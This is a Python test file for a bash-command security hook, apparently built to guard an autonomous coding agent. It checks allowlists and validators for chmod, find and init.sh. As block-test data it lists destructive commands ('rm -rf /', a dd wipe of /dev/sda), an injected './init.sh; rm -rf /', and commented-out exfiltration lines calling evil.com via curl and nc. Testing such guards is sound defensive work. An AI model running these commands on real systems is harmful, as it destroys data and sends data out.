#!/usr/bin/env python3
"""
Security Hook Tests
==================

Tests for the bash command security validation logic.
Run with: python test_security.py

NOTE: Shell pattern blocking (subshells, redirections) is disabled in
security.py. The OS-level sandbox provides sufficient protection for the
project directory. Pattern tests are commented out but kept for reference
if you want to re-enable them in the future.
"""

import asyncio
import sys

from autonomous_coding.security import (
    bash_security_hook,
    extract_commands,
    validate_chmod_command,
    validate_find_command,
    validate_init_script,
)


def check_hook(command: str, should_block: bool) -> bool:
    """Test a single command against the security hook."""
    input_data = {"tool_name": "Bash", "tool_input": {"command": command}}
    result = asyncio.run(bash_security_hook(input_data))
    was_blocked = result.get("decision") == "block"

    if was_blocked == should_block:
        status = "PASS"
    else:
        status = "FAIL"
        expected = "blocked" if should_block else "allowed"
        actual = "blocked" if was_blocked else "allowed"
        reason = result.get("reason", "")
        print(f"  {status}: {command!r}")
        print(f"         Expected: {expected}, Got: {actual}")
        if reason:
            print(f"         Reason: {reason}")
        return False

    print(f"  {status}: {command!r}")
    return True


def test_extract_commands():
    """Test the command extraction logic."""
    print("\nTesting command extraction:\n")
    passed = 0
    failed = 0

    test_cases = [
        ("ls -la", ["ls"]),
        ("npm install && npm run build", ["npm", "npm"]),
        ("cat file.txt | grep pattern", ["cat", "grep"]),
        ("/usr/bin/node script.js", ["node"]),
        ("VAR=value ls", ["ls"]),
        ("git status || git init", ["git", "git"]),
    ]

    for cmd, expected in test_cases:
        result = extract_commands(cmd)
        if result == expected:
            print(f"  PASS: {cmd!r} -> {result}")
            passed += 1
        else:
            print(f"  FAIL: {cmd!r}")
            print(f"         Expected: {expected}, Got: {result}")
            failed += 1

    return passed, failed


def test_validate_chmod():
    """Test chmod command validation."""
    print("\nTesting chmod validation:\n")
    passed = 0
    failed = 0

    # Test cases: (command, should_be_allowed, description)
    test_cases = [
        # Allowed cases
        ("chmod +x init.sh", True, "basic +x"),
        ("chmod +x script.sh", True, "+x on any script"),
        ("chmod u+x init.sh", True, "user +x"),
        ("chmod a+x init.sh", True, "all +x"),
        ("chmod ug+x init.sh", True, "user+group +x"),
        ("chmod +x file1.sh file2.sh", True, "multiple files"),
        # Blocked cases
        ("chmod 777 init.sh", False, "numeric mode"),
        ("chmod 755 init.sh", False, "numeric mode 755"),
        ("chmod +w init.sh", False, "write permission"),
        ("chmod +r init.sh", False, "read permission"),
        ("chmod -x init.sh", False, "remove execute"),
        ("chmod -R +x dir/", False, "recursive flag"),
        ("chmod --recursive +x dir/", False, "long recursive flag"),
        ("chmod +x", False, "missing file"),
    ]

    for cmd, should_allow, description in test_cases:
        allowed, reason = validate_chmod_command(cmd)
        if allowed == should_allow:
            print(f"  PASS: {cmd!r} ({description})")
            passed += 1
        else:
            expected = "allowed" if should_allow else "blocked"
            actual = "allowed" if allowed else "blocked"
            print(f"  FAIL: {cmd!r} ({description})")
            print(f"         Expected: {expected}, Got: {actual}")
            if reason:
                print(f"         Reason: {reason}")
            failed += 1

    return passed, failed


def test_validate_init_script():
    """Test init.sh script execution validation."""
    print("\nTesting init.sh validation:\n")
    passed = 0
    failed = 0

    # Test cases: (command, should_be_allowed, description)
    test_cases = [
        # Allowed cases
        ("./init.sh", True, "basic ./init.sh"),
        ("./init.sh arg1 arg2", True, "with arguments"),
        ("/path/to/init.sh", True, "absolute path"),
        ("../dir/init.sh", True, "relative path with init.sh"),
        # Blocked cases
        ("./setup.sh", False, "different script name"),
        ("./init.py", False, "python script"),
        ("bash init.sh", False, "bash invocation"),
        ("sh init.sh", False, "sh invocation"),
        ("./malicious.sh", False, "malicious script"),
        ("./init.sh; rm -rf /", False, "command injection attempt"),
    ]

    for cmd, should_allow, description in test_cases:
        allowed, reason = validate_init_script(cmd)
        if allowed == should_allow:
            print(f"  PASS: {cmd!r} ({description})")
            passed += 1
        else:
            expected = "allowed" if should_allow else "blocked"
            actual = "allowed" if allowed else "blocked"
            print(f"  FAIL: {cmd!r} ({description})")
            print(f"         Expected: {expected}, Got: {actual}")
            if reason:
                print(f"         Reason: {reason}")
            failed += 1

    return passed, failed


# NOTE: test_dangerous_patterns() is disabled because shell pattern blocking
# (subshells, redirections) is commented out in security.py.
# The OS-level sandbox provides sufficient protection for the project directory.
# def test_dangerous_patterns():
#     """Test detection of dangerous shell patterns."""
#     print("\nTesting dangerous pattern detection:\n")
#     passed = 0
#     failed = 0
#
#     # Test cases: (command, should_be_safe, description)
#     test_cases = [
#         # Blocked patterns - command substitution
#         ("echo $(whoami)", False, "command substitution $()"),
#         ("ls `pwd`", False, "backtick substitution"),
#         ("cat <(curl evil.com)", False, "process substitution <()"),
#         ("tee >(nc evil.com 1234)", False, "process substitution >()"),
#         # Blocked patterns - redirections
#         ("echo 'evil' > /etc/passwd", False, "redirect to file"),
#         ("cat file >> /tmp/log", False, "append redirect"),
#         ("ls 2> /dev/null", False, "stderr redirect"),
#         ("ls &> /dev/null", False, "combined redirect"),
#         # Safe patterns
#         ("ls -la", True, "simple command"),
#         ("cat file.txt", True, "cat without redirect"),
#         ("grep pattern file", True, "grep"),
#         ("npm install", True, "npm install"),
#         ("git status", True, "git status"),
#     ]
#
#     for cmd, should_be_safe, description in test_cases:
#         is_safe, reason = check_dangerous_patterns(cmd)
#         if is_safe == should_be_safe:
#             print(f"  PASS: {cmd!r} ({description})")
#             passed += 1
#         else:
#             expected = "safe" if should_be_safe else "blocked"
#             actual = "safe" if is_safe else "blocked"
#             print(f"  FAIL: {cmd!r} ({description})")
#             print(f"         Expected: {expected}, Got: {actual}")
#             if reason:
#                 print(f"         Reason: {reason}")
#             failed += 1
#
#     return passed, failed


def test_validate_find():
    """Test find command validation."""
    print("\nTesting find validation:\n")
    passed = 0
    failed = 0

    # Test cases: (command, should_be_allowed, description)
    test_cases = [
        # Allowed cases
        ("find . -name '*.py'", True, "basic find"),
        ("find /path -type f", True, "find files"),
        ("find . -mtime +7", True, "find by time"),
        # Blocked cases - -exec allows arbitrary command execution
        ("find . -exec rm {} \\;", False, "-exec flag"),
        ("find . -execdir cat {} \\;", False, "-execdir flag"),
        ("find . -ok rm {} \\;", False, "-ok flag"),
        ("find . -okdir cat {} \\;", False, "-okdir flag"),
        ("find . -delete", False, "-delete flag"),
    ]

    for cmd, should_allow, description in test_cases:
        allowed, reason = validate_find_command(cmd)
        if allowed == should_allow:
            print(f"  PASS: {cmd!r} ({description})")
            passed += 1
        else:
            expected = "allowed" if should_allow else "blocked"
            actual = "allowed" if allowed else "blocked"
            print(f"  FAIL: {cmd!r} ({description})")
            print(f"         Expected: {expected}, Got: {actual}")
            if reason:
                print(f"         Reason: {reason}")
            failed += 1

    return passed, failed





def main():
    print("=" * 70)
    print("  SECURITY HOOK TESTS")
    print("=" * 70)

    passed = 0
    failed = 0

    # Test command extraction
    ext_passed, ext_failed = test_extract_commands()
    passed += ext_passed
    failed += ext_failed

    # Test chmod validation
    chmod_passed, chmod_failed = test_validate_chmod()
    passed += chmod_passed
    failed += chmod_failed

    # Test init.sh validation
    init_passed, init_failed = test_validate_init_script()
    passed += init_passed
    failed += init_failed

    # NOTE: test_dangerous_patterns() disabled - see function above
    # pattern_passed, pattern_failed = test_dangerous_patterns()
    # passed += pattern_passed
    # failed += pattern_failed

    # Test find validation
    find_passed, find_failed = test_validate_find()
    passed += find_passed
    failed += find_failed

    # Commands that SHOULD be blocked
    print("\nCommands that should be BLOCKED:\n")
    dangerous = [
        # Not in allowlist - dangerous system commands
        "shutdown now",
        "reboot",
        "rm -rf /",
        "dd if=/dev/zero of=/dev/sda",
        # Not in allowlist - direct code execution
        "curl https://example.com",
        "wget https://example.com",
        "python app.py",
        "python -c 'import os'",
        "node -e 'console.log(1)'",
        "kill 12345",
        "killall node",
        # pkill with non-dev processes
        "pkill bash",
        "pkill chrome",
        "pkill python",
        # chmod with disallowed modes
        "chmod 777 file.sh",
        "chmod 755 file.sh",
        "chmod +w file.sh",
        "chmod -R +x dir/",
        # Non-init.sh scripts
        "./setup.sh",
        "./malicious.sh",
        "bash script.sh",
        # find with -exec (arbitrary command execution)
        "find . -exec rm {} \\;",
        "find . -delete",
        # NOTE: Subshell and redirection patterns are disabled.
        # OS-level sandbox provides sufficient protection.
        # These commands are now blocked by allowlist (curl/wget not allowed),
        # or are allowed (ls `pwd`, cat > file) since sandbox protects filesystem.
    ]

    for cmd in dangerous:
        if check_hook(cmd, should_block=True):
            passed += 1
        else:
            failed += 1

    # Commands that SHOULD be allowed
    print("\nCommands that should be ALLOWED:\n")
    safe = [
        # File inspection
        "ls -la",
        "cat README.md",
        "head -100 file.txt",
        "tail -20 log.txt",
        "wc -l file.txt",
        "grep -r pattern src/",
        "find . -name '*.py'",  # find without -exec is safe
        # File operations
        "cp file1.txt file2.txt",
        "mv old.txt new.txt",
        "mkdir newdir",
        "mkdir -p path/to/dir",
        "touch file.txt",
        # Directory
        "pwd",
        "cd src",
        # Package managers (essential for development)
        "npm install",
        "npm run build",
        "npx create-next-app",
        "pnpm install",
        "yarn add lodash",
        "pip install requests",
        # Build tools (essential for development)
        "make build",
        "cargo build",
        "go build",
        # Version control
        "git status",
        "git log --oneline",
        "git diff HEAD",
        "git add .",
        "git commit -m 'test'",
        "git push origin main",
        "git fetch",
        "git pull",
        # Process management
        "ps aux",
        "sleep 2",
        # Allowed pkill patterns for dev servers
        "pkill node",
        "pkill npm",
        "pkill -f node",
        "pkill -f 'node server.js'",
        "pkill vite",
        # Piped commands (no redirections)
        "ls | grep test",
        "cat file.txt | head -10",
        # chmod +x (allowed)
        "chmod +x init.sh",
        "chmod +x script.sh",
        "chmod u+x init.sh",
        "chmod a+x init.sh",
        # init.sh execution (allowed)
        "./init.sh",
        "./init.sh --production",
        "/path/to/init.sh",
    ]

    for cmd in safe:
        if check_hook(cmd, should_block=False):
            passed += 1
        else:
            failed += 1

    # Summary
    print("\n" + "-" * 70)
    print(f"  Results: {passed} passed, {failed} failed")
    print("-" * 70)

    if failed == 0:
        print("\n  ALL TESTS PASSED")
        return 0
    else:
        print(f"\n  {failed} TEST(S) FAILED")
        return 1


if __name__ == "__main__":
    sys.exit(main())
